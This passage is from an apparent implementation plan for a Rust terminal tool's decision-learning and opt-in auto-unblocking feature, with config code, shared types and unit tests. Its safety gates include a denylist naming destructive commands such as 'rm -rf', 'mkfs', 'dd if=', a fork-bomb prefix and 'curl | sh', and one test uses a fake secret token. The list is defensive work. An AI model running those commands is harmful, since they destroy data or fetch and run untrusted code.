# Decision Learning & Director Auto-Orchestration Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Record redacted human and Director unblock decisions in an append-only `0600` JSONL journal, learn reusable preference rules to inject top-5 precedents into Spec 3's `AdviceBundle`, and add an opt-in policy-gated auto-unblocking engine (`off | allowlist | rule_match`, default `off`) with hard un-overridable safety gates and `UNI-R01` surfaces.

**Architecture:** `src/config/director.rs` defines `[director]` TOML configuration (default `auto_approve = "off"`, `Eq`-safe `auto_min_confidence_bps: u16` serialized as float `0.90`, non-API-writable in `WindowManager::config_write_denied`). `src/wm/director/learning_types.rs` defines the shared event, rule, precedent, and verdict contracts so `learner.rs` (`DecisionJournal` + `RuleMemory`) and `policy.rs` (`AutoPolicyEngine` + linear-time destructive denylist) build cleanly in parallel. `learning_ops.rs` integrates journal recording, precedent injection into Spec 3's `advisor.rs`, `AutomationEvent::DirectorAutoUnblocked`, and `Action::Director(DirectorOp::...)` dispatch; UI tabs, colon/palette/help, and RPC/HTTP/MCP/CLI surfaces fan out in parallel over that single contract.

**Tech Stack:** Rust 1.88+ (Edition 2024), `serde`, `serde_json`, `toml`, `ratatui 0.30`, `crossterm 0.29`, `tempfile` (dev), existing `crate::{secure_fs, pane::redact, api::playbook, api::json, wm, config, ui, colon_command, cli}`. Zero new Cargo dependencies (no `regex` or always-on `sha2` crate — deterministic 64-bit FNV-1a and linear-time ASCII matchers only).

---

## Global Constraints

- **Prerequisite Specs:** Assumes **Spec 1** (`src/wm/director/mod.rs` with `DirectorState`, `BlockerSnapshot`, `BlockerKind`, `PaneTargetKey`, `Modal::DirectorConsole`, `src/ui/director_console.rs`, `Action::Director(DirectorOp)`) and **Spec 3** (`src/wm/director/advisor.rs` with `AdviceBundle`, `AdviceProposal`, `RiskClass`, `AdviceAction`, `build_advice_bundle`) are already merged on the working branch.
- **Module Size (`ARCH-R04`):** Keep every new/modified Rust file under `src/**/*.rs` ≤ 1000 lines (hard test backstop 1200). `src/wm/mod.rs` is at 1151 lines (add ≤ 3 lines); `src/colon_command/execute_wm.rs` is at 1186 lines (add ≤ 1 line — delegate to `execute_director.rs`).
- **Unified `Action` Dispatch (`ARCH-R01`, `UNI-R01`):** Every operation lowers to `Action::Director(DirectorOp)` through `WindowManager::apply` and is verified in `src/action_tests.rs::every_action_is_reachable_from_keymap_colon_or_rpc`.
- **Encapsulated State (`ARCH-R02`):** `WindowManager` topology fields and `DirectorState` internals remain private; expose read-only accessors or `DirectorOp` mutations only.
- **Equality Bound on `BiltermConfig`:** `BiltermConfig` derives `Eq` (`src/config/mod.rs:42`), so `DirectorConfig` stores `auto_min_confidence_bps: u16` (0..=10000, default `9000` = `0.90`) with custom float serde for TOML key `auto_min_confidence`. Likewise `AutomationEvent` derives `Eq` (`src/api/playbook.rs:13`), so `DirectorAutoUnblocked` carries `confidence_bps: u16`.
- **Secure Storage (`SEC-R01..04`):** Store `<state_dir>/director/decisions.jsonl` using `secure_fs::private_dir_in(&state_dir, "director")` (`src/secure_fs.rs:135`, `0700` dir, rejects symlinks/unsafe modes), `secure_fs::private_open_options()` (`0600` + `O_NOFOLLOW`), and `secure_fs::write_private_file` (`src/secure_fs.rs:203`, atomic rename). Rotate at **10 MB** (`10 * 1024 * 1024` bytes) keeping at most **2 backups** (`decisions.jsonl.1`, `decisions.jsonl.2`).
- **Secret Redaction & `!ECHO` Exclusion:** `crate::pane::redact::classify(command: &str) -> Option<Exclusion>` (`src/pane/redact.rs:23`) only *classifies* — it does NOT return redacted text. Whenever `classify(line) == Some(Exclusion::Secret)`, replace the entire line/value with `"[REDACTED]"`. Never record `!ECHO` password text or secret-classified payloads into `decisions.jsonl`.
- **Hard Un-Overridable Safety Gates:** `AutoPolicyEngine::evaluate` MUST refuse and escalate to human console (even if an `AllowlistRule` or approved `LearnedRule` matches) whenever ANY holds:
  1. `snapshot.password_locked == true` (`!ECHO`) OR `snapshot.read_only == true` (`PROT`)
  2. `snapshot.blocker_kind == BlockerKind::SudoPassword`
  3. Prompt tail OR proposed payload matches the destructive-action denylist (`rm -rf`, `sudo`, `mkfs`, `dd if=`, `git push --force`, `git push -f`, `DROP TABLE`, `DROP DATABASE`, `TRUNCATE TABLE`, `chmod 777`, `chmod -R 777`, `chown -R`, `:(){`, `> /dev/`, `curl | sh`, `wget | sh`)
  4. `advice.risk_class` is `RiskClass::Destructive` or `RiskClass::Unknown` (in `RuleMatch` mode)
  5. `snapshot.tool_id.is_none()` OR `snapshot.prompt_hash != expected_prompt_hash`
  6. `host_ptys == false` (`no_host_ptys` daemon)
- **Non-API-Writable `[director]` Policy:** `WindowManager::config_write_denied` (`src/wm/wm_accessors.rs:88-158`) unconditionally rejects `Action::ConfigSet("director" | "director.*", _)` and API-originated `DirectorOp::RuleApprove` / `DirectorOp::RuleReject` (even when `[api] allow_config_write = true`). Emergency global halt (`DirectorOp::AutoPause`) stays allowed so operators/agents can always stop auto-unblocking immediately; `DirectorOp::AutoResume` is denied over the API.
- **Classic OIA Golden Safety:** `render_oia_status_bar` and `render_oia_status_bar_themed` (`src/ui/oia.rs:25-53`) stay byte-identical. Show `Auto: N` / `AUTO:PAUSED` inside `DirectorConsole` and optionally on `render_oia_status_bar_with_surface` only when `auto_count > 0 || auto_paused`.
- **Verification Discipline:** Pass `-q` to cargo commands (`cargo test -q`, `cargo clippy -q --all-targets -- -D warnings`). Full gate is `./scripts/verify.sh`.

---

## File Map

| File | Responsibility | Task |
|------|----------------|------|
| `src/config/director.rs` | `[director]` TOML config (`AutoApproveMode`, `AllowlistRule`, `RuleDecision`, `PinnedRule`, `DirectorConfig`) with `0.90` float serde over `u16` bps | Task 1 |
| `src/config/mod.rs` | Wire `pub director: director::DirectorConfig` into `BiltermConfig` and `Default` | Task 1 |
| `src/wm/wm_accessors.rs` | Unconditionally deny `director` / `director.*` in `config_write_denied` | Task 1, Task 4 |
| `src/api/playbook.rs` | Add `AutomationEvent::DirectorAutoUnblocked` and JSON serializer | Task 1 |
| `src/wm/director/learning_types.rs` | Shared types (`DecisionEvent`, `LearnedRule`, `Precedent`, `AutoBlockReason`, `PolicyDecision`), `fnv1a_64`, `normalize_prompt_tail`, `compute_prompt_signature`, `redact_text` | Task 1 |
| `src/wm/director/learner.rs` | `DecisionJournal` (`0700`/`0600`, 10 MB / 2 backup rotation, `!ECHO` & secret redaction) + `RuleMemory` (top-5 precedents, rule promotion/approve/reject) | Task 2 |
| `src/wm/director/policy.rs` | Linear-time `match_destructive_pattern` + `AutoPolicyEngine` (modes, 6 hard safety gates, global pause/resume, auto counter) | Task 3 |
| `src/wm/director/learning_ops.rs` | `DirectorState` methods bridging journal, `RuleMemory`, `AutoPolicyEngine`, `AdviceBundle` precedents, and `AutomationEvent` emission | Task 4 |
| `src/wm/director/mod.rs` | Own `journal`, `memory`, `policy` on `DirectorState`; extend `DirectorOp` | Task 4 |
| `src/wm/director/advisor.rs` | Accept `precedents: Vec<String>` in `build_advice_bundle` | Task 4 |
| `src/ui/director_views.rs` | Render `Rules` tab (candidates + pinned) and `History` tab (`--auto` filter) | Task 5 |
| `src/ui/director_console.rs` | Tab switching (`R`, `H`), rule approve/reject (`p`, `x`), auto filter (`a`), global pause (`P`/`Ctrl+C`), `Auto: N` badge | Task 5 |
| `src/ui/oia.rs` | Optional `Auto: N` / `AUTO:PAUSED` badge hook when non-default | Task 5 |
| `src/colon_command/parse_director.rs` | Parse `:director policy|auto|history|rules ...` | Task 6 |
| `src/colon_command/execute_director.rs` | Execute new `DirectorOp` variants with status messages and structured `command_data` JSON | Task 6 |
| `src/ui/help_catalog.rs` | Palette entries for `:director policy|rules|history|auto pause|resume` | Task 6 |
| `src/ui/help_catalog_data.rs` | Help lines documenting new `:director` commands and console keys | Task 6 |
| `src/api/rpc_director.rs` | Handlers for `director.policy`, `director.auto.pause`, `director.auto.resume`, `director.auto.eval`, `director.history`, `director.rules`, `director.rules.approve`, `director.rules.reject` | Task 7 |
| `src/api/rpc.rs` | Register new `director.*` method names in method catalog | Task 7 |
| `src/api/rpc_dispatch.rs` | Add `"director.auto.eval"` to `PTY_REQUIRED_METHODS`; route new `director.*` methods | Task 7 |
| `src/api/http_web.rs` | REST routes under `/api/director/{policy,policy/pause,policy/resume,history,rules}` | Task 7 |
| `src/api/mcp.rs` | Extend `bilterm_director` MCP op routing | Task 7 |
| `src/cli/director_cmd.rs` | Pure argv parser for `bilterm director policy|history|rules` | Task 7 |
| `src/cli/mod.rs` | Wire `director_cmd` flags and subcommands | Task 7 |
| `src/action_tests.rs` | Add all new `DirectorOp` variants to `every_action_is_reachable_from_keymap_colon_or_rpc` | Task 8 |
| `tests/director_learning.rs` | End-to-end integration tests for safety gates, `0600` rotation, redaction, precedents, rule promotion, pause/resume, `config_write_denied`, `no_host_ptys`, `UNI-R01` | Task 8 |

---

## Parallel Execution Map

Dispatch independent tasks within the same wave concurrently (`invoke_subagent`), serializing only between waves:

```text
Wave 0 (Sequential Contract & Config Foundation)
  └── Task 1: src/config/director.rs, src/config/mod.rs, src/wm/wm_accessors.rs,
              src/api/playbook.rs, src/wm/director/learning_types.rs

Wave 1 (Parallel — strictly disjoint files)
  ├── Task 2: src/wm/director/learner.rs
  └── Task 3: src/wm/director/policy.rs

Wave 2 (Sequential Integration)
  └── Task 4: src/wm/director/learning_ops.rs, src/wm/director/mod.rs,
              src/wm/director/advisor.rs, src/wm/wm_accessors.rs (DirectorOp gate)

Wave 3 (Parallel — strictly disjoint files)
  ├── Task 5: src/ui/director_views.rs, src/ui/director_console.rs, src/ui/oia.rs
  ├── Task 6: src/colon_command/parse_director.rs, src/colon_command/execute_director.rs,
  │           src/ui/help_catalog.rs, src/ui/help_catalog_data.rs
  └── Task 7: src/api/rpc_director.rs, src/api/rpc.rs, src/api/rpc_dispatch.rs,
              src/api/http_web.rs, src/api/mcp.rs, src/cli/director_cmd.rs, src/cli/mod.rs

Wave 4 (Sequential Verification & Integration Tests)
  └── Task 8: src/action_tests.rs, tests/director_learning.rs, ./scripts/verify.sh
```

Note on `src/input/keymap_tables.rs`: line 45 already binds `Ctrl+X u` to `RemoteLinkOp::Prefill`. Do NOT overwrite existing leader chords; Spec 4's keyboard surface runs inside `Modal::DirectorConsole` (`R`, `H`, `a`, `p`, `x`, `P`/`Ctrl+C`) plus `:director ...` commands (matching `UNI-R01` without chord collisions).

---

### Task 1: `[director]` Config, Non-API-Writable Guard, `AutomationEvent::DirectorAutoUnblocked` & Shared Learning Types

**Files:**
- Create: `src/config/director.rs`
- Modify: `src/config/mod.rs:1-40` (add `pub mod director;`)
- Modify: `src/config/mod.rs:235-242` (add `pub director: director::DirectorConfig,` on `BiltermConfig`)
- Modify: `src/config/mod.rs:338-344` (initialize `director: director::DirectorConfig::default(),`)
- Modify: `src/wm/wm_accessors.rs:149-154` (deny `director` / `director.*` in `config_write_denied`)
- Modify: `src/api/playbook.rs:56-64` (add `DirectorAutoUnblocked` variant)
- Modify: `src/api/playbook.rs:153-161` (serialize `DirectorAutoUnblocked` in `to_json`)
- Create: `src/wm/director/learning_types.rs`

**Interfaces:**
- Consumes:
  - Spec 1: `crate::wm::director::BlockerKind`
  - Existing: `crate::pane::redact::{Exclusion, classify}` (`src/pane/redact.rs:11,23`)
  - Existing: `crate::wm::WindowManager::config_write_denied` (`src/wm/wm_accessors.rs:88`)
- Produces:
  - `pub enum AutoApproveMode { Off, Allowlist, RuleMatch }` (default `Off`, `as_str() -> &'static str`)
  - `pub enum RuleDecision { Allow, Deny, Ask }` (default `Ask`, `as_str() -> &'static str`)
  - `pub struct AllowlistRule { pub id: String, pub tool: String, pub blocker_kind: String, pub command_prefix: String, pub cwd_prefix: Option<String> }`
  - `pub struct PinnedRule { pub id: String, pub tool_id: String, pub blocker_kind: String, pub prompt_signature: String, pub cwd_prefix: Option<String>, pub action: String, pub decision: RuleDecision }`
  - `pub struct DirectorConfig { pub auto_approve: AutoApproveMode, pub auto_min_confidence_bps: u16, pub rule_promote_min_hits: usize, pub auto_paused: bool, pub allowlist: Vec<AllowlistRule>, pub rules: Vec<PinnedRule> }` with `auto_min_confidence(&self) -> f32`
  - `AutomationEvent::DirectorAutoUnblocked { origin: String, session: String, pane_id: usize, tool_id: String, blocker_kind: String, action: String, rule_id: String, confidence_bps: u16, reason: String }`
  - `pub struct DecisionEvent { pub ts_ms: u64, pub origin: String, pub session: String, pub tool_id: Option<String>, pub blocker_kind: String, pub prompt_signature: String, pub cwd: Option<String>, pub proposed_action: Option<String>, pub final_action: String, pub accepted_advice: Option<bool>, pub source: String }`
  - `pub struct LearnedRule { pub id: String, pub tool_id: String, pub blocker_kind: String, pub prompt_signature: String, pub summary: String, pub cwd_prefix: Option<String>, pub action: String, pub hits: usize, pub denials: usize, pub decision: Option<RuleDecision>, pub approved: bool, pub rejected: bool }`
  - `pub struct Precedent { pub prompt_signature: String, pub tool_id: Option<String>, pub blocker_kind: String, pub action: String, pub approvals: usize, pub total: usize, pub user_edited: bool, pub summary: String }`
  - `pub enum AutoBlockReason { Disabled, Paused, NoHostPtys, PasswordLocked, ReadOnly, SudoPassword, DestructivePattern(String), DisallowedRiskClass, UnknownTool, PromptHashMismatch, NoMatchingRule, LowConfidence, RuleDenied }`
  - `pub enum PolicyDecision { Allow { action: String, rule_id: String, confidence_bps: u16, reason: String }, Escalate { reason: AutoBlockReason, detail: String } }`
  - `pub fn fnv1a_64(bytes: &[u8]) -> u64`
  - `pub fn redact_text(input: &str) -> String`
  - `pub fn normalize_prompt_tail(lines: &[String]) -> String`
  - `pub fn compute_prompt_signature(lines: &[String]) -> String`
  - `pub fn blocker_kind_label(kind: &BlockerKind) -> String`
  - `pub fn cwd_matches_prefix(cwd: Option<&str>, prefix: Option<&str>) -> bool`

- [ ] **Step 1: Write failing unit tests in `src/config/director.rs`, `src/wm/director/learning_types.rs`, and `src/wm/wm_accessors.rs`**

Create `src/config/director.rs` test module (temporarily stubbing only module shell if needed):

```rust
#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn defaults_to_off_with_90_percent_confidence_and_3_hits() {
        let cfg = DirectorConfig::default();
        assert_eq!(cfg.auto_approve, AutoApproveMode::Off);
        assert_eq!(cfg.auto_min_confidence_bps, 9000);
        assert!((cfg.auto_min_confidence() - 0.90).abs() < 1e-6);
        assert_eq!(cfg.rule_promote_min_hits, 3);
        assert!(!cfg.auto_paused);
        assert!(cfg.allowlist.is_empty());
        assert!(cfg.rules.is_empty());
    }

    #[test]
    fn roundtrips_toml_confidence_float_and_allowlist() {
        let raw = r#"
auto_approve = "allowlist"
auto_min_confidence = 0.85
rule_promote_min_hits = 5
auto_paused = true

[[allowlist]]
id = "allow-cargo-test"
tool = "grok-build"
blocker_kind = "YesNo"
command_prefix = "cargo test"
cwd_prefix = "/home/user/repo"

[[rules]]
id = "pin-1"
tool_id = "agy"
blocker_kind = "ToolApproval"
prompt_signature = "abcd1234:run cargo test"
action = "choice:1"
decision = "allow"
"#;
        let cfg: DirectorConfig = toml::from_str(raw).unwrap();
        assert_eq!(cfg.auto_approve, AutoApproveMode::Allowlist);
        assert_eq!(cfg.auto_min_confidence_bps, 8500);
        assert_eq!(cfg.rule_promote_min_hits, 5);
        assert!(cfg.auto_paused);
        assert_eq!(cfg.allowlist.len(), 1);
        assert_eq!(cfg.rules.len(), 1);
        assert_eq!(cfg.rules[0].decision, RuleDecision::Allow);

        let back = toml::to_string(&cfg).unwrap();
        assert!(back.contains("auto_approve = \"allowlist\""), "{back}");
        let cfg2: DirectorConfig = toml::from_str(&back).unwrap();
        assert_eq!(cfg, cfg2);
    }

    #[test]
    fn rejects_out_of_range_confidence() {
        let raw = "auto_min_confidence = 1.5\n";
        assert!(toml::from_str::<DirectorConfig>(raw).is_err());
        let neg = "auto_min_confidence = -0.1\n";
        assert!(toml::from_str::<DirectorConfig>(neg).is_err());
    }
}
```

Add test in `src/wm/director/learning_types.rs`:

```rust
#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn prompt_signature_generalizes_paths_and_numbers_deterministically() {
        let a = vec![
            "Allow edit /home/alice/work/src/main.rs line 42?".to_string(),
            "Token count: 1200".to_string(),
        ];
        let b = vec![
            "Allow edit /home/bob/other/lib.rs line 999?".to_string(),
            "Token count: 55".to_string(),
        ];
        let sig_a = compute_prompt_signature(&a);
        let sig_b = compute_prompt_signature(&b);
        assert_eq!(sig_a, sig_b);
        assert!(sig_a.contains(':'), "expected '<hash>:<summary>', got {sig_a}");
    }

    #[test]
    fn redact_text_replaces_secret_lines_without_leaking_value() {
        let raw = "step 1 ok\nexport API_TOKEN=hunter2-super-secret-value\nAllow [y/N]?";
        let scrubbed = redact_text(raw);
        assert!(!scrubbed.contains("hunter2"), "secret leaked: {scrubbed}");
        assert!(scrubbed.contains("[REDACTED]"), "missing marker: {scrubbed}");
        assert!(scrubbed.contains("Allow [y/N]?"));
    }

    #[test]
    fn cwd_prefix_checks_component_boundary() {
        assert!(cwd_matches_prefix(Some("/srv/repo/sub"), Some("/srv/repo")));
        assert!(cwd_matches_prefix(Some("/srv/repo"), Some("/srv/repo")));
        assert!(!cwd_matches_prefix(Some("/srv/repo-other"), Some("/srv/repo")));
        assert!(!cwd_matches_prefix(None, Some("/srv/repo")));
        assert!(cwd_matches_prefix(None, None));
    }
}
```

Add test in `src/wm/wm_accessors.rs` (under `#[cfg(test)] mod tests` at bottom of file) verifying `config_write_denied` blocks `director` and `director.*` even with `allow_config_write = true`, plus test in `src/api/playbook.rs` verifying `AutomationEvent::DirectorAutoUnblocked::to_json()`.

- [ ] **Step 2: Run tests to verify they fail**

Run: `cargo test -q --lib config::director::tests`
Expected: FAIL (`module director not found`).

- [ ] **Step 3: Implement `src/config/director.rs`, `src/wm/director/learning_types.rs`, and minimal edits to `src/config/mod.rs`, `src/wm/wm_accessors.rs`, `src/api/playbook.rs`**

`src/config/director.rs`:

```rust
//! `[director]` configuration for decision learning and opt-in auto-orchestration (Spec 4).
//!
//! All keys under `[director]` are non-API-writable (`WindowManager::config_write_denied`).

use serde::{Deserialize, Deserializer, Serialize, Serializer, de};

/// Default minimum confidence threshold (`0.90` = `9000` basis points).
pub const DEFAULT_AUTO_MIN_CONFIDENCE_BPS: u16 = 9000;
/// Default consecutive approvals with zero denials required to surface a candidate rule.
pub const DEFAULT_RULE_PROMOTE_MIN_HITS: usize = 3;

/// Auto-unblock policy mode (`[director] auto_approve`). Defaults to [`Self::Off`].
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AutoApproveMode {
    /// Suggest-Only. Never dispatches input automatically.
    #[default]
    Off,
    /// Only auto-unblocks items matching explicit user-authored `[director.allowlist]` entries.
    Allowlist,
    /// Auto-unblocks on explicit allowlist match OR human-approved `LearnedRule` + Spec 3 advice agreement.
    RuleMatch,
}

impl AutoApproveMode {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Off => "off",
            Self::Allowlist => "allowlist",
            Self::RuleMatch => "rule_match",
        }
    }
}

/// Operator verdict persisted for a promoted/pinned rule (`[director.rules]`).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RuleDecision {
    Allow,
    Deny,
    #[default]
    Ask,
}

impl RuleDecision {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Allow => "allow",
            Self::Deny => "deny",
            Self::Ask => "ask",
        }
    }

    pub fn parse_str(raw: &str) -> Result<Self, String> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "allow" => Ok(Self::Allow),
            "deny" => Ok(Self::Deny),
            "ask" => Ok(Self::Ask),
            other => Err(format!("invalid rule decision '{other}' (expected allow, deny, or ask)")),
        }
    }
}

/// Explicit user-authored allowlist entry (`[[director.allowlist]]`).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct AllowlistRule {
    pub id: String,
    pub tool: String,
    pub blocker_kind: String,
    pub command_prefix: String,
    pub cwd_prefix: Option<String>,
}

/// Operator-approved rule persisted in `[director.rules]`.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct PinnedRule {
    pub id: String,
    pub tool_id: String,
    pub blocker_kind: String,
    pub prompt_signature: String,
    pub cwd_prefix: Option<String>,
    pub action: String,
    pub decision: RuleDecision,
}

fn default_confidence_bps() -> u16 {
    DEFAULT_AUTO_MIN_CONFIDENCE_BPS
}

fn default_promote_min_hits() -> usize {
    DEFAULT_RULE_PROMOTE_MIN_HITS
}

fn serialize_confidence_bps<S: Serializer>(bps: &u16, s: S) -> Result<S::Ok, S::Error> {
    s.serialize_f64(f64::from(*bps) / 10_000.0)
}

fn deserialize_confidence_bps<'de, D: Deserializer<'de>>(d: D) -> Result<u16, D::Error> {
    struct ConfidenceVisitor;
    impl de::Visitor<'_> for ConfidenceVisitor {
        type Value = u16;
        fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
            f.write_str("a confidence float in 0.0..=1.0")
        }
        fn visit_f64<E: de::Error>(self, v: f64) -> Result<u16, E> {
            if !v.is_finite() || !(0.0..=1.0).contains(&v) {
                return Err(E::custom(format!("auto_min_confidence must be in 0.0..=1.0, got {v}")));
            }
            Ok((v * 10_000.0).round() as u16)
        }
        fn visit_i64<E: de::Error>(self, v: i64) -> Result<u16, E> {
            self.visit_f64(v as f64)
        }
        fn visit_u64<E: de::Error>(self, v: u64) -> Result<u16, E> {
            self.visit_f64(v as f64)
        }
    }
    d.deserialize_any(ConfidenceVisitor)
}

/// `[director]` section of `config.toml` (Spec 4). Stored with integer basis points to satisfy `BiltermConfig: Eq`.
/// Note: Extend Spec 1 + Spec 3's `src/config/director.rs::DirectorConfig` in place (preserving `enabled`,
/// `sweep_batch_sessions`, `sweep_interval_ms`, `snooze_default_secs`, `daemon_sockets`, and `advisor_*` fields).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct DirectorConfig {
    pub auto_approve: AutoApproveMode,
    #[serde(
        rename = "auto_min_confidence",
        default = "default_confidence_bps",
        serialize_with = "serialize_confidence_bps",
        deserialize_with = "deserialize_confidence_bps"
    )]
    pub auto_min_confidence_bps: u16,
    #[serde(default = "default_promote_min_hits")]
    pub rule_promote_min_hits: usize,
    pub auto_paused: bool,
    pub allowlist: Vec<AllowlistRule>,
    pub rules: Vec<PinnedRule>,
}

impl Default for DirectorConfig {
    fn default() -> Self {
        Self {
            auto_approve: AutoApproveMode::Off,
            auto_min_confidence_bps: DEFAULT_AUTO_MIN_CONFIDENCE_BPS,
            rule_promote_min_hits: DEFAULT_RULE_PROMOTE_MIN_HITS,
            auto_paused: false,
            allowlist: Vec::new(),
            rules: Vec::new(),
        }
    }
}

impl DirectorConfig {
    /// Returns `auto_min_confidence_bps` scaled to `0.0..=1.0`.
    pub fn auto_min_confidence(&self) -> f32 {
        f32::from(self.auto_min_confidence_bps) / 10_000.0
    }
}
```

`src/wm/director/learning_types.rs`:

```rust
//! Shared contracts for Spec 4 decision learning (`learner.rs`) and policy auto-orchestration (`policy.rs`).

use serde::{Deserialize, Serialize};

use super::BlockerKind;
use crate::config::director::RuleDecision;
use crate::pane::redact::{Exclusion, classify};

/// Recorded human or Director decision appended to `<state_dir>/director/decisions.jsonl`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct DecisionEvent {
    pub ts_ms: u64,
    pub origin: String,
    pub session: String,
    pub tool_id: Option<String>,
    pub blocker_kind: String,
    /// Normalized hash + redacted pattern summary (`"<16-hex>:<summary>"`).
    pub prompt_signature: String,
    pub cwd: Option<String>,
    /// Rank-1 `AdviceProposal` action string if present when the decision ran.
    pub proposed_action: Option<String>,
    /// Executed action, e.g. `"choice:1"`, `"text:..."`, `"deny"`, `"interrupt"`, `"snooze"`.
    pub final_action: String,
    /// `Some(true)` if rank-1 advice used verbatim, `Some(false)` if overridden/edited, `None` if no advice.
    pub accepted_advice: Option<bool>,
    /// `"human:console"` | `"human:rpc"` | `"director:auto"`.
    pub source: String,
}

/// Candidate or operator-approved rule synthesized from [`DecisionEvent`] history.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct LearnedRule {
    pub id: String,
    pub tool_id: String,
    pub blocker_kind: String,
    pub prompt_signature: String,
    pub summary: String,
    pub cwd_prefix: Option<String>,
    pub action: String,
    pub hits: usize,
    pub denials: usize,
    pub decision: Option<RuleDecision>,
    pub approved: bool,
    pub rejected: bool,
}

/// Compact precedent summary injected into Spec 3's `AdviceBundle.precedents`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Precedent {
    pub prompt_signature: String,
    pub tool_id: Option<String>,
    pub blocker_kind: String,
    pub action: String,
    pub approvals: usize,
    pub total: usize,
    pub user_edited: bool,
    pub summary: String,
}

/// Why [`AutoPolicyEngine`](super::policy::AutoPolicyEngine) refused auto-execution.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AutoBlockReason {
    Disabled,
    Paused,
    NoHostPtys,
    PasswordLocked,
    ReadOnly,
    SudoPassword,
    DestructivePattern(String),
    DisallowedRiskClass,
    UnknownTool,
    PromptHashMismatch,
    NoMatchingRule,
    LowConfidence,
    RuleDenied,
}

impl AutoBlockReason {
    pub const fn code(&self) -> &'static str {
        match self {
            Self::Disabled => "disabled",
            Self::Paused => "paused",
            Self::NoHostPtys => "no_host_ptys",
            Self::PasswordLocked => "password_locked",
            Self::ReadOnly => "read_only",
            Self::SudoPassword => "sudo_password",
            Self::DestructivePattern(_) => "destructive_pattern",
            Self::DisallowedRiskClass => "disallowed_risk_class",
            Self::UnknownTool => "unknown_tool",
            Self::PromptHashMismatch => "prompt_hash_mismatch",
            Self::NoMatchingRule => "no_matching_rule",
            Self::LowConfidence => "low_confidence",
            Self::RuleDenied => "rule_denied",
        }
    }
}

/// Verdict emitted by `AutoPolicyEngine::evaluate`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub enum PolicyDecision {
    Allow {
        action: String,
        rule_id: String,
        confidence_bps: u16,
        reason: String,
    },
    Escalate {
        reason: AutoBlockReason,
        detail: String,
    },
}

/// Deterministic 64-bit FNV-1a hash (stable across Rust versions and platforms).
pub fn fnv1a_64(bytes: &[u8]) -> u64 {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    for &b in bytes {
        hash ^= u64::from(b);
        hash = hash.wrapping_mul(0x0100_0000_01b3);
    }
    hash
}

/// Stable string label for a `BlockerKind` variant.
pub fn blocker_kind_label(kind: &BlockerKind) -> String {
    match kind {
        BlockerKind::SudoPassword => "SudoPassword".to_string(),
        BlockerKind::McpPermission => "McpPermission".to_string(),
        BlockerKind::FileWrite => "FileWrite".to_string(),
        BlockerKind::ToolApproval => "ToolApproval".to_string(),
        BlockerKind::YesNo => "YesNo".to_string(),
        BlockerKind::Stall => "Stall".to_string(),
        BlockerKind::Custom(name) => format!("Custom({name})"),
    }
}

/// Scrubs any secret-classified line using `crate::pane::redact::classify`.
/// Lines flagged as `Exclusion::Secret` are replaced entirely with `"[REDACTED]"`.
pub fn redact_text(input: &str) -> String {
    input
        .lines()
        .map(|line| {
            if classify(line) == Some(Exclusion::Secret) {
                "[REDACTED]"
            } else {
                line
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// Generalizes filesystem paths and integer literals so recurring prompts share a signature.
pub fn normalize_prompt_tail(lines: &[String]) -> String {
    let mut out = Vec::with_capacity(lines.len());
    for line in lines {
        let scrubbed = if classify(line) == Some(Exclusion::Secret) {
            "[REDACTED]".to_string()
        } else {
            line.split_whitespace()
                .map(generalize_token)
                .collect::<Vec<_>>()
                .join(" ")
        };
        if !scrubbed.is_empty() {
            out.push(scrubbed);
        }
    }
    out.join(" | ")
}

fn generalize_token(tok: &str) -> &str {
    if tok.starts_with('/') || tok.starts_with("./") || tok.starts_with("~/") {
        return "<PATH>";
    }
    if tok.len() >= 2 && tok.bytes().all(|b| b.is_ascii_digit() || matches!(b, ':' | '.' | '-')) {
        if tok.bytes().any(|b| b.is_ascii_digit()) {
            return "<NUM>";
        }
    }
    if !tok.is_empty() && tok.bytes().all(|b| b.is_ascii_digit()) {
        return "<NUM>";
    }
    // Trim trailing punctuation for numeric/path checks like "42?" or "42,".
    let core = tok.trim_end_matches(|c: char| matches!(c, '?' | ',' | ';' | ':' | ')' | ']'));
    if !core.is_empty() && core.bytes().all(|b| b.is_ascii_digit()) {
        return "<NUM>";
    }
    tok
}

/// Computes `"<16-hex-fnv1a>:<redacted-summary>"` (summary capped at 120 chars).
pub fn compute_prompt_signature(lines: &[String]) -> String {
    let normalized = normalize_prompt_tail(lines);
    let hash = fnv1a_64(normalized.as_bytes());
    let summary: String = normalized.chars().take(120).collect();
    format!("{hash:016x}:{summary}")
}

/// Checks whether `cwd` sits at or beneath `prefix` on a path-separator boundary.
pub fn cwd_matches_prefix(cwd: Option<&str>, prefix: Option<&str>) -> bool {
    let Some(pfx) = prefix.map(str::trim).filter(|s| !s.is_empty()) else {
        return true;
    };
    let Some(cur) = cwd.map(str::trim).filter(|s| !s.is_empty()) else {
        return false;
    };
    let pfx_norm = pfx.trim_end_matches('/');
    if pfx_norm.is_empty() {
        return cur.starts_with('/');
    }
    cur == pfx_norm
        || cur
            .strip_prefix(pfx_norm)
            .is_some_and(|rest| rest.starts_with('/') || rest.starts_with('\\'))
}
```

In `src/config/mod.rs`:
